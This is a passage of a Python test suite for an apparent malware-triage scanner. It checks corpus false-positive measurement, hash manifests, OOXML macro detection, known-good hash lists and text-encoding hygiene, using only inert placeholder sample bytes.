    result = corpus_module.scan_corpus(tmp_path, per_file=True)

    assert len(result.per_file) == len(written)
    serialised = json.dumps(result.to_dict()["per_file"])
    assert str(tmp_path) not in serialised
    for path in written:
        assert path.name not in serialised
    for record in result.per_file:
        assert record["label"] == "benign"
        assert len(record["sha256"]) == 64
        # A count of members, not their names: a member name is a path
        # inside somebody else's file and this record carries no paths.
        assert set(record) == {"label", "sha256", "size_bytes", "severity",
                              "keys", "gate_keys", "members", "family"}
        assert set(record["gate_keys"]) <= set(record["keys"])


def test_a_corpus_can_be_restricted_to_an_extension(tmp_path):
    """The measurement a home directory makes impossible without it. 14,099
    of one machine's 31,499 files were a single application's compressed
    audio cache, so a sample of 500 drawn at random held 3 PDFs and no
    spreadsheets, and the rate it produced described the cache."""
    benign = tmp_path / "benign"
    benign.mkdir()
    for name in ("a.pdf", "b.PDF", "c.ncw", "d.ncw", "e.docx"):
        (benign / name).write_bytes(b"%PDF-1.7\n" + b"\x00" * 200)

    result = corpus_module.scan_corpus(tmp_path, extensions=["pdf", ".DOCX"])

    assert result.files == {"benign": 3}
    assert result.selected_extensions == [".pdf", ".docx"]
    assert result.to_dict()["selected_extensions"] == [".pdf", ".docx"]
    assert "restricted to .pdf, .docx" in corpus_module.render(result)


def test_the_selection_is_what_gets_sampled_from(tmp_path):
    """A sample is drawn from the selection, not from the directory. If the
    denominator were the directory, a restricted run would report a rate over
    files it never opened."""
    benign = tmp_path / "benign"
    benign.mkdir()
    for index in range(10):
        (benign / f"doc{index}.pdf").write_bytes(b"%PDF-1.7\n" + b"\x00" * 200)
    for index in range(90):
        (benign / f"cache{index}.ncw").write_bytes(b"\x17" * 200)

    result = corpus_module.scan_corpus(tmp_path, extensions=[".pdf"], limit=4)

    assert result.files == {"benign": 4}
    assert result.available == {"benign": 10}


def test_an_extension_is_spelled_three_ways_and_means_one_thing(tmp_path):
    """`docx`, `.docx` and `.DOCX` are one selection. An unnormalised list
    fails silently: it matches nothing and reports a rate over zero files."""
    assert corpus_module._normalise_extensions(
        ["docx", ".DOCX", " .pdf ", "", "pdf"]) == [".docx", ".pdf"]


def test_restricting_to_nothing_leaves_the_population_alone(tmp_path):
    """An absent selection is not an empty one. The flag is optional and the
    unrestricted run is still the default."""
    benign = tmp_path / "benign"
    benign.mkdir()
    (benign / "a.pdf").write_bytes(b"%PDF-1.7\n" + b"\x00" * 200)
    (benign / "b.ncw").write_bytes(b"\x17" * 200)

    for extensions in (None, []):
        result = corpus_module.scan_corpus(tmp_path, extensions=extensions)
        assert result.files == {"benign": 2}
        assert result.selected_extensions == []
        assert "selected_extensions" not in result.to_dict()
        assert "restricted to" not in corpus_module.render(result)


def test_corpus_command_says_when_a_selection_matched_nothing(tmp_path, capsys):
    """A different failure from an empty directory, with a different fix, so
    it gets its own sentence. The directory was full; the selection was
    wrong."""
    benign = tmp_path / "benign"
    benign.mkdir()
    (benign / "a.ncw").write_bytes(b"\x17" * 200)

    code = cli.main(["corpus", str(tmp_path), "--extension", "docx"])

    assert code == cli.EXIT_USAGE
    assert "no files matching .docx were found" in capsys.readouterr().err


def _manifest_corpus(tmp_path, count=5):
    benign = tmp_path / "benign"
    benign.mkdir()
    for index in range(count):
        (benign / f"f{index}.bin").write_bytes(f"sample {index}".encode() * 40)
    return benign


def test_a_manifest_notices_a_corpus_that_lost_files(tmp_path):
    """The reason this exists. A corpus of samples is a corpus an antivirus
    removes files from, and the ones it takes first are the ones it
    recognised - so a recall figure over what survived is biased upward by
    exactly the files that would have proved the tool works."""
    benign = _manifest_corpus(tmp_path)
    first = corpus_module.scan_corpus(tmp_path)
    manifest = tmp_path / "corpus.manifest.json"
    corpus_module.write_manifest(first, manifest)

    (benign / "f1.bin").unlink()
    (benign / "f3.bin").unlink()
    second = corpus_module.scan_corpus(tmp_path)
    second.manifest = corpus_module.compare_manifest(
        second, corpus_module.read_manifest(manifest))

    assert second.manifest["benign"] == {
        "expected": 5, "seen": 3, "missing": 2, "unexpected": 0}
    assert "benign manifest: 3 of 5, 2 MISSING" in corpus_module.render(second)


def test_a_manifest_carries_hashes_and_nothing_else(tmp_path):
    """It is meant to be committed beside a measurement, and a list of the
    filenames in a malicious corpus is a description of somebody's sample
    collection."""
    benign = _manifest_corpus(tmp_path, count=3)
    result = corpus_module.scan_corpus(tmp_path)
    manifest = tmp_path / "corpus.manifest.json"
    corpus_module.write_manifest(result, manifest)

    text = manifest.read_text(encoding="utf-8")
    assert str(tmp_path) not in text
    for path in benign.iterdir():
        assert path.name not in text
    payload = json.loads(text)
    assert payload["version"] == 1
    assert len(payload["labels"]["benign"]) == 3
    assert all(len(digest) == 64 for digest in payload["labels"]["benign"])


def test_a_manifest_says_nothing_when_the_corpus_is_intact(tmp_path):
    _manifest_corpus(tmp_path, count=4)
    result = corpus_module.scan_corpus(tmp_path)
    manifest = tmp_path / "corpus.manifest.json"
    corpus_module.write_manifest(result, manifest)

    again = corpus_module.scan_corpus(tmp_path)
    again.manifest = corpus_module.compare_manifest(
        again, corpus_module.read_manifest(manifest))

    assert again.manifest["benign"]["missing"] == 0
    assert "all present" in corpus_module.render(again)


def test_a_file_added_since_the_manifest_is_counted_separately(tmp_path):
    """Growing is not the same failure as shrinking, and reporting them as
    one number would hide a corpus that did both at once."""
    benign = _manifest_corpus(tmp_path, count=3)
    manifest = tmp_path / "corpus.manifest.json"
    corpus_module.write_manifest(corpus_module.scan_corpus(tmp_path), manifest)

    (benign / "f0.bin").unlink()
    (benign / "new.bin").write_bytes(b"a later arrival" * 40)
    result = corpus_module.scan_corpus(tmp_path)
    result.manifest = corpus_module.compare_manifest(
        result, corpus_module.read_manifest(manifest))

    assert result.manifest["benign"] == {
        "expected": 3, "seen": 3, "missing": 1, "unexpected": 1}
    assert "1 MISSING, 1 not in the manifest" in corpus_module.render(result)


def test_the_hash_list_never_reaches_the_corpus_artefact(tmp_path):
    """`--per-file` is opt-in because a corpus directory describes somebody's
    sample collection. The hashes this run keeps for manifest comparison must
    not become a back door into that."""
    _manifest_corpus(tmp_path, count=3)
    result = corpus_module.scan_corpus(tmp_path)

    assert len(result.scanned["benign"]) == 3
    assert "scanned" not in result.to_dict()
    assert "per_file" not in result.to_dict()


def test_a_manifest_notices_one_copy_of_a_file_going(tmp_path):
    """A corpus with two copies of a file and one of them deleted has lost a
    file. Compared as sets the two runs hold the same contents, and the
    manifest said "all present" over a denominator that had shrunk."""
    benign = _manifest_corpus(tmp_path, count=3)
    (benign / "copy.bin").write_bytes((benign / "f0.bin").read_bytes())
    manifest = tmp_path / "corpus.manifest.json"
    corpus_module.write_manifest(corpus_module.scan_corpus(tmp_path), manifest)

    (benign / "copy.bin").unlink()
    result = corpus_module.scan_corpus(tmp_path)
    result.manifest = corpus_module.compare_manifest(
        result, corpus_module.read_manifest(manifest))

    assert result.manifest["benign"] == {
        "expected": 4, "seen": 3, "missing": 1, "unexpected": 0}
    assert "benign manifest: 3 of 4, 1 MISSING" in corpus_module.render(result)


def test_a_copy_added_since_the_manifest_is_unexpected(tmp_path):
    benign = _manifest_corpus(tmp_path, count=3)
    manifest = tmp_path / "corpus.manifest.json"
    corpus_module.write_manifest(corpus_module.scan_corpus(tmp_path), manifest)

    (benign / "copy.bin").write_bytes((benign / "f1.bin").read_bytes())
    result = corpus_module.scan_corpus(tmp_path)
    result.manifest = corpus_module.compare_manifest(
        result, corpus_module.read_manifest(manifest))

    assert result.manifest["benign"] == {
        "expected": 3, "seen": 4, "missing": 0, "unexpected": 1}


def test_the_corpus_report_says_how_many_files_are_copies(tmp_path):
    """Every rate is over files, and a Downloads folder holds the same file
    twice more often than not. The copies are counted, as a CI user meets
    each one; the line says how many different contents that was."""
    benign = _manifest_corpus(tmp_path, count=4)
    (benign / "copy1.bin").write_bytes((benign / "f0.bin").read_bytes())
    (benign / "copy2.bin").write_bytes((benign / "f0.bin").read_bytes())
    (benign / "copy3.bin").write_bytes((benign / "f2.bin").read_bytes())
    result = corpus_module.scan_corpus(tmp_path)

    assert result.files["benign"] == 7
    assert result.distinct() == {"benign": 4}
    payload = result.to_dict()
    assert payload["distinct"] == {"benign": 4}
    assert payload["hashed"] == {"benign": 7}
    assert "scanned" not in payload
    assert ("benign distinct contents: 4 of 7 (3 are copies)"
            in corpus_module.render(result))


def test_a_corpus_without_copies_does_not_say_so(tmp_path):
    _manifest_corpus(tmp_path, count=3)
    result = corpus_module.scan_corpus(tmp_path)

    assert result.to_dict()["distinct"] == {"benign": 3}
    assert "distinct contents" not in corpus_module.render(result)


def test_a_single_copy_reads_as_one(tmp_path):
    benign = _manifest_corpus(tmp_path, count=2)
    (benign / "copy.bin").write_bytes((benign / "f0.bin").read_bytes())
    result = corpus_module.scan_corpus(tmp_path)

    assert ("benign distinct contents: 2 of 3 (1 is a copy)"
            in corpus_module.render(result))


def test_a_file_without_a_hash_is_not_counted_as_distinct(tmp_path, monkeypatch):
    """Distinct is a count of hashes, so a file the run could not hash is not
    in it. Said out loud rather than read as a copy, which it is not."""
    _manifest_corpus(tmp_path, count=2)
    monkeypatch.setattr(parallel_module, "analyse",
                        lambda path, *a, **k: _corpus_report({}))
    result = corpus_module.scan_corpus(tmp_path)

    assert result.to_dict()["hashed"] == {}
    assert ("benign distinct contents: 0 of 2 (2 not hashed)"
            in corpus_module.render(result))


def test_writing_a_manifest_of_a_sample_is_refused(tmp_path, capsys):
    """A mistake that produces a plausible file rather than an error: a
    manifest of 500 sampled files looks exactly like a manifest of a 500 file
    corpus, and every later run would report thousands missing."""
    _manifest_corpus(tmp_path)
    code = cli.main(["corpus", str(tmp_path), "--limit", "2",
                     "--write-manifest", str(tmp_path / "m.json")])

    assert code == cli.EXIT_USAGE
    assert "cannot be combined with --limit" in capsys.readouterr().err
    assert not (tmp_path / "m.json").exists()


def test_a_manifest_that_is_not_one_is_a_usage_error(tmp_path, capsys):
    _manifest_corpus(tmp_path)
    bad = tmp_path / "notes.json"
    bad.write_text('{"hashes": []}', encoding="utf-8")

    code = cli.main(["corpus", str(tmp_path), "--manifest", str(bad)])

    assert code == cli.EXIT_USAGE
    assert "not a corpus manifest" in capsys.readouterr().err


def test_the_corpus_command_writes_and_then_checks_a_manifest(tmp_path, capsys):
    _manifest_corpus(tmp_path)
    manifest = tmp_path / "m.json"

    assert cli.main(["corpus", str(tmp_path),
                     "--write-manifest", str(manifest)]) == cli.EXIT_CLEAN
    capsys.readouterr()
    (tmp_path / "benign" / "f2.bin").unlink()
    assert cli.main(["corpus", str(tmp_path),
                     "--manifest", str(manifest)]) == cli.EXIT_CLEAN

    assert "benign manifest: 4 of 5, 1 MISSING" in capsys.readouterr().out


_OOXML_PARTS = [("[Content_Types].xml", b'<?xml version="1.0"?><Types/>'),
                ("word/document.xml", b"<?xml version='1.0'?><w:document/>" + b" " * 200)]
_VBA_PART = ("word/vbaProject.bin", b"\xd0\xcf\x11\xe0" + b"\x00" * 400)


def _ooxml(write, name, parts):
    return write(name, _zip_bytes(parts))


def test_a_document_is_told_from_a_plain_archive_by_its_members(write):
    """A DOCX, a JAR and an APK are the same four bytes, so 58 real documents
    came back from the corpus as `zip 58`, which answered nothing about
    documents. The answer lives in the member names and nowhere else."""
    document = analyse(_ooxml(write, "report.docx", _OOXML_PARTS))
    archive = analyse(write("backup.zip", _zip_bytes([("notes.txt", b"ordinary" * 40)])))
    jar = analyse(write("lib.jar", _zip_bytes([
        ("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\n"),
        ("a/B.class", b"\xca\xfe\xba\xbe" + bytes(200))])))

    assert document.data["archive"]["container_kind"] == "ooxml"
    assert jar.data["archive"]["container_kind"] == "jar"
    assert archive.data["archive"]["container_kind"] is None
    # The magic number still says zip for all three, and still should.
    for report in (document, archive, jar):
        assert report.data["filetype"]["family"] == "zip"


def test_the_kind_is_read_from_members_not_from_the_extension(write):
    """Renaming a DOCX does not make it a ZIP, and renaming a ZIP does not
    make it a document. The whole project reads bytes rather than names and
    this is no exception."""
    renamed = analyse(_ooxml(write, "invoice.zip", _OOXML_PARTS))
    pretender = analyse(write("report.docx", _zip_bytes([("a.txt", b"nothing" * 40)])))

    assert renamed.data["archive"]["container_kind"] == "ooxml"
    assert pretender.data["archive"]["container_kind"] is None


def test_the_corpus_breakdown_reports_the_document_rather_than_the_zip(write):
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign",
                          analyse(_ooxml(write, "report.docx", _OOXML_PARTS)), False)
    corpus_module._record(result, "benign",
                          analyse(write("backup.zip",
                                        _zip_bytes([("a.txt", b"ordinary" * 40)]))), False)

    assert result.families == {"benign": {"ooxml": 1, "zip": 1}}


def test_a_macro_project_is_reported_when_the_name_allows_it(write):
    """Ordinary in most organisations, so `low`. This project does not put a
    key at the gate without a false positive rate behind it, and macros are
    not an exception to that because they feel dangerous."""
    report = analyse(_ooxml(write, "budget.docm", _OOXML_PARTS + [_VBA_PART]))

    assert report.data["archive"]["macro_project"] is True
    assert report.data["archive"]["macro_capable_name"] is True
    finding = next(f for f in report.findings if f["key"] == "ooxml_macros")
    assert finding["severity"] == "low"


def test_a_macro_project_under_a_name_that_forbids_it_is_its_own_finding(write):
    """The more interesting half: the name promises a document that cannot
    run code and the content carries code. Separated from the ordinary case
    so a corpus can price them apart, and held at `low` for now for the same
    reason every other key here was."""
    report = analyse(_ooxml(write, "invoice.docx", _OOXML_PARTS + [_VBA_PART]))

    keys = {f["key"] for f in report.findings}
    assert "ooxml_macros_unexpected" in keys
    assert "ooxml_macros" not in keys
    assert report.data["archive"]["macro_capable_name"] is False


def test_a_document_without_macros_says_nothing_about_macros(write):
    report = analyse(_ooxml(write, "report.docx", _OOXML_PARTS))
    assert report.data["archive"]["macro_project"] is False
    assert not [f for f in report.findings if f["key"].startswith("ooxml_macros")]


def test_the_macro_member_is_found_wherever_it_sits(write):
    """Word puts it under `word/`, Excel under `xl/`, and nothing stops a
    container putting it somewhere else entirely."""
    for part in ("xl/vbaProject.bin", "ppt/vbaProject.bin", "vbaProject.bin",
                 "word/VBAPROJECT.BIN"):
        report = analyse(_ooxml(write, "book.xlsm",
                                _OOXML_PARTS + [(part, b"\xd0\xcf\x11\xe0" + bytes(400))]))
        assert report.data["archive"]["macro_project"] is True, part


def test_a_member_name_spelled_with_backslashes_still_counts(write):
    """The v0.5.0 lesson, one layer up. A container writes whatever separator
    it likes into the name, and `zipfile` preserves it, so a document storing
    `word\\vbaProject.bin` would have read as macro-free against a check that
    only knew about forward slashes."""
    report = analyse(_ooxml(write, "budget.docm", _OOXML_PARTS + [
        ("word\\vbaProject.bin", b"\xd0\xcf\x11\xe0" + bytes(400))]))
    assert report.data["archive"]["macro_project"] is True


def test_a_member_merely_named_after_the_macro_project_does_not_count(write):
    """The check is the member's own name, not a substring of its path. A
    screenshot called `vbaProject.bin.png` is a screenshot, and a rule that
    matched anywhere in the name would report macros on a document that has
    none."""
    report = analyse(_ooxml(write, "report.docx", _OOXML_PARTS + [
        ("word/media/vbaProject.bin.png", b"\x89PNG\r\n\x1a\n" + bytes(200)),
        ("word/notvbaProject.bin", b"\x00" * 200)]))

    assert report.data["archive"]["macro_project"] is False
    assert not [f for f in report.findings if f["key"].startswith("ooxml_macros")]


def test_a_truncated_listing_cannot_prove_there_are_no_macros(write):
    """Absence of evidence. A container built to put its VBA project last
    would read as clean once the budget stopped the walk, so the report says
    the absence proves nothing rather than letting it read as a clean bill."""
    parts = _OOXML_PARTS + [(f"word/media/image{n}.png", b"\x89PNG\r\n\x1a\n" + bytes(64))
                            for n in range(40)]
    report = analyse(_ooxml(write, "report.docx", parts),
                     config={**DEFAULT_CONFIG, "archive_max_entries": 5})
    archive = report.data["archive"]

    assert archive["truncated"] is True
    assert archive["macro_project"] is False
    assert any("not evidence that there is none" in problem
               for problem in archive["parse_errors"])


def test_a_truncated_listing_that_did_find_macros_says_so_plainly(write):
    """The caveat is about an absence. Having found one, there is nothing
    uncertain left to say."""
    parts = [_OOXML_PARTS[0], _VBA_PART] + [
        (f"word/media/image{n}.png", b"\x89PNG\r\n\x1a\n" + bytes(64)) for n in range(40)]
    report = analyse(_ooxml(write, "report.docm", parts),
                     config={**DEFAULT_CONFIG, "archive_max_entries": 5})
    archive = report.data["archive"]

    assert archive["truncated"] is True
    assert archive["macro_project"] is True
    # The macro caveat specifically. This used to assert no "not evidence"
    # message at all, which was the same thing until relationships gained a
    # caveat of their own; that one is correct here, since no external
    # relationship was found in a walk that stopped early.
    assert not any("no macro project is not evidence" in problem
                   for problem in archive["parse_errors"])


def test_nothing_ooxml_reaches_the_gate(write):
    """Both macro keys are `low` on purpose. Raising either is a decision a
    document corpus makes, not one an argument about macros makes."""
    report = analyse(_ooxml(write, "invoice.docx", _OOXML_PARTS + [_VBA_PART]))
    worst = {f["severity"] for f in report.findings if f["key"].startswith("ooxml")}
    assert worst <= {"info", "low"}


def _sha256(path):
    return hashlib.sha256(path.read_bytes()).hexdigest()


def test_a_vouched_for_file_still_reports_everything_it_found(write):
    """The known-good set buys a build that does not fail. It does not buy a
    file that looks clean: every finding is still there at its real severity,
    and `report.severity` still says what the file is worth."""
    path = write("invoice.pdf", b"MZ" + b"\x00" * 1024)
    report = analyse(path)
    assert report.severity == "high"

    known_module.mark(report, {_sha256(path)})

    assert report.data["known_good"]["matched"] is True
    assert report.severity == "high"
    assert "extension_mismatch" in {f["key"] for f in report.findings}
    assert at_gate(report, cli.GATE_SEVERITY) is False


def test_a_set_built_by_a_caller_may_be_spelled_in_upper_case(tmp_path):
    """`load` lowercases what it reads, but `scan_files` takes a set from the
    caller and nothing makes them use `load` to build it. A comparison that
    assumed lowercase would vouch for nothing and say nothing."""
    benign = tmp_path / "benign"
    benign.mkdir()
    path = benign / "invoice.pdf"
    path.write_bytes(b"MZ" + b"\x00" * 1024)

    result = corpus_module.scan_corpus(tmp_path,
                                       known_good={_sha256(path).upper()})

    assert result.known_good == {"benign": 1}
    assert result.flagged == {}


def test_a_file_outside_the_set_is_untouched(write):
    path = write("invoice.pdf", b"MZ" + b"\x00" * 1024)
    report = analyse(path)
    known_module.mark(report, {"0" * 64})

    assert report.data["known_good"]["matched"] is False
    assert at_gate(report, cli.GATE_SEVERITY) is True


def test_an_archive_is_not_vouched_for_by_a_known_good_member(write, tmp_path):
    """The file's own digest, not any member's. An installer carrying a
    dropper is not known-good because its readme is."""
    inner = write("notes.txt", b"an ordinary file" * 40)
    path = write("bundle.zip", _zip_bytes([
        ("notes.txt", inner.read_bytes()),
        ("invoice.pdf", b"MZ" + b"\x00" * 1024)]))
    report = analyse(path)

    known_module.mark(report, {_sha256(inner)})

    assert report.data["known_good"]["matched"] is False
    assert at_gate(report, cli.GATE_SEVERITY) is True


def test_the_exit_code_and_the_harness_agree_about_a_vouched_file(write, tmp_path):
    """The v0.5.5 defect, which cost a release to find: two computations of
    one question drifted apart. There is one now, and this pins that both
    callers use it."""
    benign = tmp_path / "benign"
    benign.mkdir()
    path = benign / "invoice.pdf"
    path.write_bytes(b"MZ" + b"\x00" * 1024)
    vouched = {_sha256(path)}

    result = corpus_module.scan_corpus(tmp_path, known_good=vouched)
    report = analyse(path)
    known_module.mark(report, vouched)

    assert result.flagged == {}
    assert at_gate(report, cli.GATE_SEVERITY) is False
    assert result.known_good == {"benign": 1}
    # The finding is still counted. What the set changed is the gate.
    assert "extension_mismatch" in result.keys


def test_the_corpus_says_how_many_it_was_told_to_let_through(write, tmp_path):
    """A false positive rate computed after quietly removing files is not
    one."""
    benign = tmp_path / "benign"
    benign.mkdir()
    for index in range(4):
        (benign / f"f{index}.pdf").write_bytes(b"MZ" + bytes(1024) + bytes([index]))
    vouched = {_sha256(benign / "f0.pdf"), _sha256(benign / "f1.pdf")}

    result = corpus_module.scan_corpus(tmp_path, known_good=vouched)

    assert result.known_good == {"benign": 2}
    assert result.flagged == {"benign": 2}
    assert result.false_positive_rate() == 0.5
    assert "benign known-good: 2 file(s) vouched for" in corpus_module.render(result)
    assert result.to_dict()["known_good"] == {"benign": 2}


def test_a_vouched_file_is_not_a_sole_cause_or_a_newly_flagged_one(tmp_path):
    """The marginal counts are about the gate, and a vouched file is not at
    it. Counting one as the sole cause of a flag it does not produce would
    put a number in the counterfactual that no change could ever realise."""
    benign = tmp_path / "benign"
    benign.mkdir()
    path = benign / "invoice.pdf"
    path.write_bytes(b"MZ" + b"\x00" * 1024)

    result = corpus_module.scan_corpus(tmp_path, known_good={_sha256(path)})

    assert result.keys["extension_mismatch"].sole_cause == 0
    for outcome in result.keys.values():
        assert outcome.would_newly_flag == 0


def test_nothing_is_vouched_for_without_a_set(tmp_path):
    benign = tmp_path / "benign"
    benign.mkdir()
    (benign / "invoice.pdf").write_bytes(b"MZ" + b"\x00" * 1024)

    result = corpus_module.scan_corpus(tmp_path)

    assert result.known_good == {}
    assert result.flagged == {"benign": 1}
    assert "known-good" not in corpus_module.render(result)


def test_a_hash_list_reads_from_text_or_from_a_manifest(tmp_path):
    digest = "a" * 64
    text = tmp_path / "good.txt"
    text.write_text(f"# from the build\n{digest.upper()}\n\n", encoding="utf-8")
    manifest = tmp_path / "good.json"
    manifest.write_text(json.dumps({"version": 1, "labels": {"benign": [digest]}}),
                        encoding="utf-8")

    assert known_module.load(text) == {digest}
    assert known_module.load(manifest) == {digest}


def test_a_list_this_tool_half_understood_is_refused(tmp_path):
    """A list half of which is MD5 would otherwise load as a working set that
    silently vouches for nothing, and the caller would never learn."""
    bad = tmp_path / "good.txt"
    bad.write_text("a" * 64 + "\n" + "b" * 32 + "\n", encoding="utf-8")

    with pytest.raises(ValueError, match="not a SHA-256"):
        known_module.load(bad)


def test_an_empty_hash_list_is_refused(tmp_path):
    empty = tmp_path / "good.txt"
    empty.write_text("# nothing but a comment\n", encoding="utf-8")

    with pytest.raises(ValueError, match="holds no hashes"):
        known_module.load(empty)


def test_the_scan_command_lets_a_vouched_file_exit_clean(tmp_path, capsys):
    path = tmp_path / "invoice.pdf"
    path.write_bytes(b"MZ" + b"\x00" * 1024)
    good = tmp_path / "good.txt"
    good.write_text(_sha256(path) + "\n", encoding="utf-8")

    assert cli.main(["scan", str(path)]) == cli.EXIT_FINDINGS
    assert cli.main(["scan", str(path), "--known-good", str(good)]) == cli.EXIT_CLEAN
    # And it still said what it found.
    assert "extension_mismatch" in capsys.readouterr().out


def test_the_scan_command_refuses_a_hash_list_it_cannot_read(tmp_path, capsys):
    path = tmp_path / "a.bin"
    path.write_bytes(b"hello" * 40)
    bad = tmp_path / "good.txt"
    bad.write_text("not a hash\n", encoding="utf-8")

    assert cli.main(["scan", str(path), "--known-good", str(bad)]) == cli.EXIT_USAGE
    assert "not a SHA-256" in capsys.readouterr().err


def test_corpus_rejects_a_root_that_is_not_a_directory(tmp_path):
    target = tmp_path / "file.bin"
    target.write_bytes(b"x")
    with pytest.raises(NotADirectoryError):
        corpus_module.scan_corpus(target)


def test_corpus_renders_without_a_corpus():
    """An empty result renders rather than dividing by zero, because the way
    somebody finds out they pointed it at the wrong directory is by reading
    the output."""
    text = corpus_module.render(corpus_module.CorpusResult())
    assert "no labelled files" in text
    assert "no benign files" in text
    assert "no malicious files" in text


def test_corpus_render_states_both_sides_of_the_counterfactual():
    text = corpus_module.render_counterfactual(_hand_corpus())
    assert "raising to the gate" in text and "lowering below the gate" in text
    # The marginal figures, not the gross ones: `a` fires on 3 and unflags 2.
    assert "fires on 3, unflags 2" in text
    assert "20.0%" in text


# Corpus harness, through the CLI


def _corpus_dir(tmp_path):
    write_samples(tmp_path / "benign")
    return tmp_path


def test_corpus_command_reports_and_exits_clean(tmp_path, capsys):
    """A measurement that fails a build because it came back with a number
    nobody asked a question about is a measurement people stop running."""
    assert cli.main(["corpus", str(_corpus_dir(tmp_path))]) == cli.EXIT_CLEAN
    out = capsys.readouterr().out
    assert "gate (medium+)" in out
    assert "no malicious files" in out
    assert "counterfactual" not in out


def test_corpus_command_prints_the_counterfactual_when_asked(tmp_path, capsys):
    cli.main(["corpus", str(_corpus_dir(tmp_path)), "--counterfactual"])
    out = capsys.readouterr().out
    assert "counterfactual over" in out
    assert "raising to the gate" in out


def test_corpus_command_writes_json(tmp_path):
    out = tmp_path / "corpus.json"
    cli.main(["corpus", str(_corpus_dir(tmp_path)), "-q", "--json", str(out)])
    written = json.loads(out.read_text(encoding="utf-8"))

    assert written["gate"]["severity"] == cli.GATE_SEVERITY
    assert written["counterfactual"]["available"] is True
    assert "per_file" not in written
    assert str(tmp_path) not in out.read_text(encoding="utf-8")


def test_corpus_command_per_file_reaches_the_json(tmp_path):
    out = tmp_path / "corpus.json"
    cli.main(["corpus", str(_corpus_dir(tmp_path)), "-q", "--per-file",
              "--json", str(out)])
    written = json.loads(out.read_text(encoding="utf-8"))
    assert len(written["per_file"]) == len(list((tmp_path / "benign").iterdir()))


def test_corpus_command_enforces_a_stated_threshold(tmp_path, capsys):
    """The bundled samples flag well above 5%, which is the point: the flag has
    to be able to fail, or pinning a measured rate in CI proves nothing."""
    root = str(_corpus_dir(tmp_path))
    assert cli.main(["corpus", root, "-q",
                     "--max-false-positive-rate", "0.05"]) == cli.EXIT_FINDINGS
    assert "exceeds" in capsys.readouterr().err
    assert cli.main(["corpus", root, "-q",
                     "--max-false-positive-rate", "1.0"]) == cli.EXIT_CLEAN


def test_corpus_command_writes_its_json_even_when_the_threshold_fails(tmp_path):
    """The run that fails is the run you want the numbers from."""
    out = tmp_path / "corpus.json"
    code = cli.main(["corpus", str(_corpus_dir(tmp_path)), "-q", "--json",
                     str(out), "--max-false-positive-rate", "0.0"])
    assert code == cli.EXIT_FINDINGS
    assert json.loads(out.read_text(encoding="utf-8"))["files"]["benign"] > 0


def test_corpus_command_rejects_a_percentage_mistaken_for_a_fraction(tmp_path, capsys):
    """`--max-false-positive-rate 5` meaning five percent is the mistake
    somebody will make, and it would otherwise pass silently forever."""
    root = str(_corpus_dir(tmp_path))
    assert cli.main(["corpus", root, "-q",
                     "--max-false-positive-rate", "5"]) == cli.EXIT_USAGE
    assert "fraction between 0 and 1" in capsys.readouterr().err


def test_corpus_command_rejects_a_threshold_with_nothing_to_measure(tmp_path, capsys):
    """Malicious files only. Passing a false positive threshold here would be
    a build that goes green because nothing was checked."""
    (tmp_path / "malicious").mkdir()
    (tmp_path / "malicious" / "x.bin").write_bytes(b"MZ" + b"\x00" * 64)
    code = cli.main(["corpus", str(tmp_path), "-q",
                     "--max-false-positive-rate", "0.05"])
    assert code == cli.EXIT_USAGE
    assert "needs benign files" in capsys.readouterr().err


def test_corpus_command_says_what_a_label_directory_is(tmp_path, capsys):
    """The likely mistake is pointing it at the directory of files rather than
    at the root above the label directories, so the error names the labels."""
    (tmp_path / "notes").mkdir()
    (tmp_path / "notes" / "x.bin").write_bytes(b"x")
    assert cli.main(["corpus", str(tmp_path), "-q"]) == cli.EXIT_USAGE
    err = capsys.readouterr().err
    assert "benign" in err and "malicious" in err


def test_corpus_command_rejects_a_missing_directory(tmp_path, capsys):
    assert cli.main(["corpus", str(tmp_path / "nope"), "-q"]) == cli.EXIT_USAGE
    assert "no such directory" in capsys.readouterr().err


# Text encoding
#
# These exist because two tests shipped broken on Windows for a whole release.
# `Path.read_text()` with no encoding uses the *locale* encoding, which is
# UTF-8 on Linux and cp1252 on a default Windows install. This repository's
# files are UTF-8, and `README.md` draws its architecture diagram with box
# characters: `┐` is `e2 94 90`, and `0x90` is one of the five bytes cp1252
# leaves undefined. So `read_text()` raises `UnicodeDecodeError` there and
# nowhere else.
#
# The v0.4.1 note said the README tests were "verified from the public clone",
# and they were - on Linux, which is the whole point. A test that reads a file
# is a test of that file *and of the environment's idea of what a file is*.


def _text_io_calls(path):
    """Every text-mode read or write in a source file, and whether it says
    which encoding it means."""
    found = []
    source = path.read_text(encoding="utf-8")
    lines = source.splitlines()
    for node in ast.walk(ast.parse(source)):
        if not isinstance(node, ast.Call):
            continue
        if isinstance(node.func, ast.Attribute):
            name = node.func.attr
        elif isinstance(node.func, ast.Name):
            name = node.func.id
        else:
            continue
        if name not in ("read_text", "write_text", "open"):
            continue
        # Binary mode has no encoding to state, which is the correct way to
        # read a sample and the reason the extractors are unaffected by any
        # of this.
        literals = [a.value for a in node.args if isinstance(a, ast.Constant)
                    and isinstance(a.value, str)]
        if any("b" in literal for literal in literals):
            continue
        # An archive API named `open` takes no encoding and returns bytes.
        # The call says so on its own line rather than the test guessing from
        # the receiver's name, which would be a rule about variable naming
        # dressed up as a rule about encodings.
        if "# binary api" in lines[node.lineno - 1].lower():
            continue
        stated = any(keyword.arg == "encoding" for keyword in node.keywords)
        found.append((name, node.lineno, stated))
    return found


def _repo_sources():
    root = Path(__file__).resolve().parent.parent
    return sorted(list((root / "maltriage").rglob("*.py")) + [Path(__file__)])


def test_every_text_read_and_write_states_its_encoding():
    """The guard, rather than the fix. Adding `encoding="utf-8"` to the two
    failing calls would have left thirty more waiting for the next person on
    Windows to find one at a time."""
    offences = [f"{path.name}:{line} {name}() does not state an encoding"
                for path in _repo_sources()
                for name, line, stated in _text_io_calls(path) if not stated]
    assert not offences, (
        "text I/O with no encoding uses the locale's, which differs between "
        "Linux and Windows:\n  " + "\n  ".join(offences))


def test_the_repository_is_utf8_and_not_merely_ascii():
    """If every file here were ASCII the rule above would be untestable and
    the defect would return the moment somebody typed an em dash. It is not:
    this records which files actually carry the bytes, so a Windows run has
    something to fail on if the encodings are ever dropped again."""
    root = Path(__file__).resolve().parent.parent
    carriers = {}
    for path in sorted(root.rglob("*")):
        if not path.is_file() or ".git" in path.parts:
            continue
        if path.suffix not in (".py", ".md", ".toml", ".yar", ".txt"):
            continue
        raw = path.read_bytes()
        raw.decode("utf-8")           # every text file here is UTF-8, no exceptions
        if any(byte > 127 for byte in raw):
